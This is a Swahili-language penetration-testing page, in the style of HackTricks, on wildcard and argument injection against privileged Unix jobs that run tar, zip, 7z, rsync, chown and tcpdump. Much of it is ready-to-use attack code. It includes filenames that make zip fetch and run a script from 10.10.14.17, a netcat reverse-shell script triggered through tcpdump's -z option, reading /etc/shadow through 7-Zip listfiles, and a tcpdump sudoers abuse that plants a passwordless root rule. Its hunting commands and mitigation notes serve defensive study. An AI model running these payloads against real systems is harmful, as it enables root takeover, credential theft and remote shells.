# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Mbinu za Wildcard za Kuepuka Mitego

{{#include ../../banners/hacktricks-training.md}}

> Uingizaji wa hoja kwa kadi-mwitu (pia huitwa *glob*) **hutokea** wakati hati yenye ruhusa za juu inaendesha programu ya Unix kama vile `tar`, `chown`, `rsync`, `zip`, `7z`, … ikiwa na kadi-mwitu isiyonukuliwa kama `*`.  
> Kwa kuwa ganda hupanua kadi-mwitu **kabla** ya kuendesha programu, mshambulizi anayeweza kuunda faili kwenye saraka ya kazi anaweza kubuni majina ya faili yanayoanza na `-` ili yafasiriwe kama **chaguo badala ya data**, na hivyo kuingiza kisiri chaguo-bendera zozote au hata amri.<sup>[[6]](#references)</sup>
> Ukurasa huu unakusanya mbinu muhimu na utafiti wa hivi karibuni hadi mwaka 2026.

Kwa kutafuta kazi zenye ruhusa za juu, tazama [vipima-muda vya cron na systemd](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Kwa kuangalia uwezekano mahususi wa rsync kwa daemon, tazama [upimaji wa usalama wa rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## chown / chmod

Unaweza **kunakili mmiliki/kikundi au biti za ruhusa kutoka kwa faili ya marejeleo** kwa kutumia vibaya bendera ya `--reference` wakati jina la faili linalofanana na chaguo linapanuliwa na wildcard.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Wakati root itakapoendesha baadaye kitu kama hiki:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

`--reference=.drf.php` iliyopanuliwa hubatilisha mmiliki/hali iliyowekwa wazi, na kusababisha faili zinazolingana kurithi metadata kutoka kwa `.drf.php` (na, kwa usanidi ulio hapo juu, kuzifanya ziandikike na mshambuliaji).<sup>[[6]](#references)</sup>

Kagua programu saidizi yenye ruhusa za juu yote, si mstari wake wa `chown` pekee. Kubadilisha umiliki kunaweza kufuta biti za set-user-ID au set-group-ID; [POSIX huacha hali ya ruhusa za juu ifafanuliwe na utekelezaji](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). `chmod` ya baadaye katika kazi hiyo hiyo inaweza kurejesha biti hizo kwenye faili ilizochagua awali, na kubadilisha matokeo. Thibitisha mpangilio halisi wa amri, saraka ya glob inayoweza kuandikwa, faili iliyoathiriwa na jinsi viungo vinavyoshughulikiwa, mmiliki na hali itakayopatikana, na iwapo mfumo wa faili unaheshimu set-user-ID kabla ya kuichukulia hii kuwa njia ya kupata ruhusa za kutekeleza. Ikiwa programu saidizi haisomeki, hatua hizo hazijulikani.

*PoC na zana*: [`wildpwn`](https://github.com/localh0t/wildpwn) (shambulio lililounganishwa).<sup>[[7]](#references)</sup>
Tazama pia makala ya kawaida ya DefenseCode kwa maelezo.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` katika hati yenye ruhusa za juu

Kagua hati inayoendeshwa na root ambayo hunakili kutoka kwenye saraka ya kazi iliyochaguliwa na mwito kwa kutumia glob ya kawaida, kama vile `cp .version * /etc/app/staged/`, wakati mtumiaji mwenye ruhusa za chini anaweza kuunda majina ya faili humo. GNU `cp` inaweza kuchanganua jina la faili linaloanza kwa kistari na kupanuliwa kutoka `*` kama chaguo. Chaguo lake la `--preserve=mode` linaweza kuhifadhi biti za hali ya chanzo kwenye nakala mpya, na `--target-directory` inaweza kubadilisha mahali nakala inakokwenda. Athari yoyote kati ya hizi inahitaji kuthibitisha tawi halisi la hati, hali ya mahali pa kunakilia, ruhusa zinazotumika, sera ya mfumo wa faili, na tabia ya GNU `cp`; maandishi ya kanuni ya sudo au hati pekee hayathibitishi kupandishwa kwa ruhusa. Kuweka `./` mwanzoni mwa hoja au kukatisha uchanganuzi wa chaguo kwa `--` huzuia tafsiri hii ya jina linaloanza kwa kistari katika GNU `cp` ([Maswali Yanayoulizwa Mara kwa Mara ya GNU Coreutils](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [mwongozo wa `cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Tekeleza amri zozote kwa kutumia vibaya kipengele cha **checkpoint** cha GNU tar na vitendo vya checkpoint.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Mara root inapoendesha, kwa mfano, `tar -czf /root/backup.tgz *`, `shell.sh` hutekelezwa kama root.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>tahadhari kuhusu kubatilisha kibana cha bsdtar / macOS

`tar` chaguomsingi kwenye matoleo ya hivi karibuni ya macOS (kinachotegemea `libarchive`) *hakitoi* kiolesura cha GNU tar cha `--checkpoint`, lakini bsdtar huandika kuhusu **--use-compress-program** kwa kuchagua programu ya nje ya kubana.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Wakati hati yenye ruhusa za juu inapoendesha `tar -cf backup.tar *`, hii huchagua `sh` kupitia `PATH` ya mwathiriwa na bsdtar huianzisha kama kibana.<sup>[[11]](#references)</sup> Hili linathibitisha uingizaji wa chaguo, lakini peke yake si njia ya kuaminika ya kutekeleza amri yoyote: jina la faili lililoundwa na kadi-mwitu haliwezi kuwa na `/`, na bsdtar hutoa data ya kumbukumbu badala ya amri ya ganda iliyochaguliwa na mshambuliaji. Utekelezaji wa msimbo pia unahitaji programu inayoweza kudhibitiwa, inayopatikana kupitia `PATH`, au njia nyingine ya hoja inayoweza kutaja programu yenye manufaa.

---

## rsync

`rsync` hukuruhusu kubatilisha ganda la mbali au programu ya mbali kupitia bendera za mstari wa amri kama vile `-e` na `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Ikiwa baadaye root itaweka kumbukumbu ya saraka hiyo kwa `rsync -az * backup:/srv/`, bendera iliyoingizwa inaweza kuendesha ganda kupitia utaratibu wa ganda la mbali.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (hali ya `rsync`).

---

## 7-Zip / 7z / 7za

Hata hati yenye ruhusa za juu inapoweka *kwa tahadhari* kiambishi `--` kabla ya kadi-mwitu (ili kuzuia uchanganuzi wa chaguo), CLI ya 7-Zip hukubali **faili za orodha ya faili** kwa kuweka kiambishi `@` kabla ya jina la faili. Kuchanganya hilo na kiungo cha mfano hukuwezesha *kuiba faili zozote*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Ikiwa root itaendesha kitu kama hiki:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip itajaribu kusoma `root.txt` (→ `/etc/shadow`) kama orodha ya faili na itasitisha shughuli, huku **ikichapisha yaliyomo kwenye stderr**.<sup>[[13]](#references)</sup>

Hili bado hufanya kazi licha ya `-- *` kwa sababu CLI ya 7-Zip hukubali waziwazi majina ya faili ya kawaida na `@listfiles` kama ingizo za nafasi, kwa hiyo jina halisi la faili kama `@root.txt` bado huchukuliwa kwa namna maalum.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Uingizaji wa jina la kumbukumbu katika Info-ZIP `zip -T`

Kuna sehemu nyingine hatarishi wakati kifuniko chenye ruhusa za juu **kinapojaribu kumbukumbu iliyopewa jina na mshambulizi** kwa kutumia `zip -T`, hata kama kifuniko kinapitisha jina hilo kama hoja moja iliyonukuliwa na hakipanui kamwe `*`. Matoleo ya Unix Info-ZIP yaliyoathiriwa huingiza njia ya faili ya kumbukumbu kwenye amri inayotumika kuendesha programu ya kuijaribu. Herufi maalumu za ganda kwenye **jina la faili** la kumbukumbu, si ingizo la kumbukumbu wala chaguo `-TT` lililodungwa, zinaweza kusababisha msimbo kuendeshwa kwa utambulisho wa kifuniko.<sup>[[19]](#references)[[20]](#references)</sup>

Kagua hali ya viraka vya kifurushi kilichosakinishwa: Debian ilisahihisha hili katika `zip` 3.0-16, na viraka vya kurudisha vilivyotolewa na wachuuzi vinaweza kutumia toleo tofauti. Toleo la macOS la `zip` halikuathiriwa katika ripoti ya awali.<sup>[[19]](#references)[[21]](#references)</sup>

Katika saraka ya majaribio inayoweza kutupwa kwenye toleo lililoathiriwa, jaribio hili lisilo hatari huunda kumbukumbu ambayo jina lake halisi lina sintaksia ya ganda, kisha huomba `zip -T` iijaribu. Faili ya alama inaonyesha kuwa amri ya programu ya majaribio ilichanganuliwa na ganda; **hai** hitaji udhibiti wa yaliyomo kwenye kumbukumbu zaidi ya kuunda kumbukumbu halali.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Majina ya faili za washiriki yanayofanana na chaguo

Kuna mbinu nyingine mbili za vitendo zinazotumika programu inapopitisha majina ya faili yanayodhibitiwa na mtumiaji kwa `zip` (kupitia kadi-mwitu au kwa kuorodhesha majina bila `--`). Hizi zinahitaji udhibiti wa hoja zinazopitishwa kama *washiriki* , badala ya njia ya kumbukumbu.<sup>[[2]](#references)[[3]](#references)</sup>

- RCE kupitia kiunganishi cha majaribio: `-T` huwasha “jaribu kumbukumbu” na `-TT <cmd>` hubadilisha programu ya majaribio kwa programu yoyote (umbo refu: `--unzip-command <cmd>`). Ikiwa unaweza kuingiza majina ya faili yanayoanza na `-`, gawanya bendera katika majina tofauti ya faili ili uchanganuzi wa chaguo fupi ufanye kazi.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Vidokezo
- USIJARIBU jina moja la faili kama `'-T -TT <cmd>'` — chaguo fupi huchanganuliwa herufi moja baada ya nyingine na halitafanya kazi. Tumia tokeni tofauti kama ilivyoonyeshwa.<sup>[[3]](#references)</sup>
- Ikiwa programu huondoa mikwaju kutoka kwa majina ya faili, pakua kutoka kwa seva pangishi/anwani ya IP pekee (njia chaguomsingi `/index.html`) na uhifadhi ndani ya kompyuta kwa kutumia `-O`, kisha utekeleze.<sup>[[3]](#references)</sup>
- Unaweza kutatua hitilafu za uchanganuzi kwa `-sc` (onyesha argv iliyochakatwa) au `-h2` (msaada zaidi) ili kuelewa jinsi tokeni zako zinavyotumiwa.<sup>[[3]](#references)</sup>

Mfano (tabia ya ndani ya zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Kuvujisha/kuiba data: Ikiwa safu ya wavuti itaonyesha stdout/stderr ya `zip` (jambo la kawaida kwa vifungashio rahisi), bendera zilizoingizwa kama `--help` au hitilafu kutokana na chaguo zisizo sahihi zitaonekana kwenye jibu la HTTP, na hivyo kuthibitisha uingizaji wa mstari wa amri na kusaidia kurekebisha mzigo wa mashambulizi.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Wagombea wa ziada wa kuingiza chaguo

Wakati kifungashio chenye mapendeleo kinapanua saraka inayoweza kuandikwa kwa kutumia kinyago cha wildcard, inafaa kuangalia vihusishi hivi vya chaguo vilivyoandikwa.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Programu ya jozi | Alama ya kutumia vibaya | Athari |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Pitisha mfuatano wa amri kwa shell |
| `git`   | `-c core.sshCommand=<cmd>` | Tumia `<cmd>` badala ya SSH kwa uchukuaji/utumaji wa Git |
| `scp`   | `-S <program>` | Tumia programu mbadala ya muunganisho inayooana na SSH |

Misingi hii ni ukaguzi muhimu zaidi ya mifano ya kawaida ya *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Kutafuta vifungashio na kazi zilizo hatarini

Uchunguzi wa hivi karibuni wa visa na mwongozo wa utambuzi unaonyesha kuwa uingizaji wa wildcard/argv si tatizo la **cron + tar** pekee tena.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Aina hiyo hiyo ya hitilafu inaendelea kujitokeza katika:

- vipengele vya wavuti vinavyopakua "kila kitu kama zip/tar" kutoka kwenye saraka za upakiaji zinazodhibitiwa na mshambulizi
- shell za utatuzi za wachuuzi/vifaa zinazofichua kifungashio cha **tcpdump** chenye sehemu za jina la faili/kichujio zinazodhibitiwa na mshambulizi
- kazi za chelezo au mzunguko zinazotumia `tar`, `rsync`, `7z`, `zip`, `chown`, au `chmod` kwenye saraka zinazoweza kuandikwa

Amri muhimu za uchunguzi wa awali (amri ya `pspy` hutumia alama zake zilizoandikwa za matukio ya mchakato/faili na muda wa vipindi).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Vigezo vya haraka:

- `-- *` ni suluhisho zuri kwa zana nyingi za GNU, lakini **si** kwa `7z`/`7za` kwa sababu `@listfiles` huchanganuliwa kando.<sup>[[13]](#references)</sup>
- Kwa `zip`, tafuta vifungashio vinavyotaja moja kwa moja majina ya faili yanayodhibitiwa na mtumiaji; mgawanyo wa chaguo fupi (`-T` + `-TT <cmd>`) bado hufanya kazi hata bila kinyago cha shell.<sup>[[2]](#references)[[3]](#references)</sup>
- Kwa `tcpdump`, zingatia hasa vifungashio vinavyokuruhusu kudhibiti hoja za **majina ya faili za matokeo**, **mipangilio ya mzunguko**, au **uchezaji upya wa faili za kunasa** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>Vihusishi vya mzunguko wa tcpdump (-G/-W/-z): utekelezaji wa msimbo kiholela kupitia uingizaji wa argv katika vifungashio

Wakati shell yenye vizuizi au kifungashio cha muuzaji kinapounda mstari wa amri wa `tcpdump` kwa kuunganisha sehemu zinazodhibitiwa na mtumiaji (kwa mfano, kigezo cha "jina la faili") bila kuweka alama za kunukuu/uthibitishaji mkali, unaweza kuingiza kwa siri alama za ziada za `tcpdump`. Mchanganyiko wa `-G` (mzunguko unaotegemea muda), `-W` (kikomo cha idadi ya faili), na `-z <cmd>` (amri baada ya mzunguko) huwezesha utekelezaji wa amri yoyote kama mtumiaji anayeendesha tcpdump (mara nyingi root kwenye vifaa).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Unaweza kushawishi `argv` inayopitishwa kwa `tcpdump` (kwa mfano, kupitia kifungashio kama `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Kifungashio hakichuji nafasi au tokeni zinazoanza na `-` katika sehemu ya jina la faili.<sup>[[4]](#references)</sup>

PoC ya kawaida (hutekeleza hati ya reverse shell kutoka kwenye njia inayoweza kuandikiwa).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` huzungusha kila sekunde, na `-W 1` husimama baada ya faili moja kuzungushwa; kunasa lazima kupokee pakiti inayolingana kabla ya mzungusho.<sup>[[18]](#references)</sup>
- `-z <cmd>` huendesha amri ya baada ya mzungusho mara moja kwa kila mzungusho na hupitisha njia ya faili ya hifadhi iliyofungwa kama hoja; hakikisha ushughulikiaji wa hoja za hati/mkalimani unaendana na payload yako.<sup>[[18]](#references)</sup>

Lahaja zisizohitaji hifadhi inayoweza kuondolewa:

- Ikiwa una primitive nyingine yoyote ya kuandika faili (kwa mfano, wrapper tofauti ya amri inayoruhusu kuelekeza matokeo), weka hati yako kwenye njia inayojulikana na uanzishe `-z /path/script.sh`; ikiwa inahitajika, hati iitishe `/bin/sh` yenyewe.<sup>[[18]](#references)</sup>
- Ikiwa wrapper ya muuzaji inakuruhusu kuchagua njia ya faili inayozungushwa, kagua udhibiti huo wa njia tu kwa pamoja na amri ya baada ya mzungusho inayochanganua hoja yake ya faili ya hifadhi; udhibiti wa njia pekee hautekelezi maudhui ya faili.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump yenye vibambo vya wildcard/hoja za ziada → uandishi/usomaji kiholela na root

Mfano wa usanidi mbaya wa sudoers:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

Kanuni hii inaacha chaguo kadhaa zipatikane kupitia kichanganuzi kilichoandikwa kwenye nyaraka za tcpdump:<sup>[[3]](#references)[[18]](#references)</sup>
- Globi ya `*` na mifumo ruhusuvi huwekea vikwazo hoja ya kwanza tu ya `-w`. `tcpdump` hukubali chaguo nyingi za `-w`; la mwisho ndilo hutumika.<sup>[[3]](#references)[[18]](#references)</sup>
- Kanuni hii haifungi chaguo nyingine, kwa hivyo `-Z`, `-r`, `-V`, n.k. zinaruhusiwa.<sup>[[3]](#references)[[18]](#references)</sup>

Primitive husika zimeandikwa hapa chini.<sup>[[3]](#references)[[18]](#references)</sup>
- Batilisha njia lengwa kwa kutumia `-w` ya pili (ya kwanza hutimiza tu masharti ya sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Tumia uelekezaji wa njia ndani ya `-w` ya kwanza ili kutoka nje ya mti uliowekewa vikwazo.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Lazimisha umiliki wa matokeo kwa kutumia `-Z root` (huunda faili zinazomilikiwa na root popote).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Andika kwa muundo wa PCAP kwa kucheza tena faili ya kunasa iliyotengenezwa kupitia `-r`. Matokeo ya `-w` yanajumuisha vichwa vya binary vya PCAP, kwa hiyo **si** uandishi wa jumla wa baiti kiholela kwa usahihi kamili. Kisomaji maandishi kama sudoers bado kinaweza kukubali mstari wa baadaye wa mzigo hata baada ya kukataa kichwa kuwa sintaksia batili; thibitisha tabia hiyo ya kisomaji kabla ya kutegemea andiko hilo.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Cheza tena PCAP yenye mstari wa sudoers uliopachikwa</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Soma faili yoyote/uvuaji wa siri kwa `-V <file>` (hutafsiri orodha ya faili za hifadhi). Ujumbe wa hitilafu mara nyingi hurudia mistari, na hivyo kufichua maudhui.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: Uingizaji wa hoja za Zip hadi RCE + usanidi usio sahihi wa sudo ya tcpdump na upandishaji wa haki](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - Mlolongo Kamili wa Unyonyaji](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - Uingizaji unaowezekana wa Shell kupitia Wildcard umegunduliwa](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Kurudi Katika Wakati Ujao: Herufi-Mwakilishi za Unix Zimezidi Mipaka (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [Matumizi ya GNU Coreutils `chown`](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [Matumizi ya GNU Coreutils `chmod`](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [Vituo vya ukaguzi vya GNU tar](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [Mwongozo wa bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [Mwongozo wa rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [Sintaksia ya mstari wa amri ya 7-Zip](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [Mwongozo wa flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [Mwongozo wa OpenBSD `scp`](https://man.openbsd.org/scp)
- [18] [Mwongozo wa tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Uingizaji wa amri kupitia chaguo la test la Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Ufichuzi wa uingizaji wa amri kupitia chaguo la test la Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - Marekebisho ya udungaji wa amri ya Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
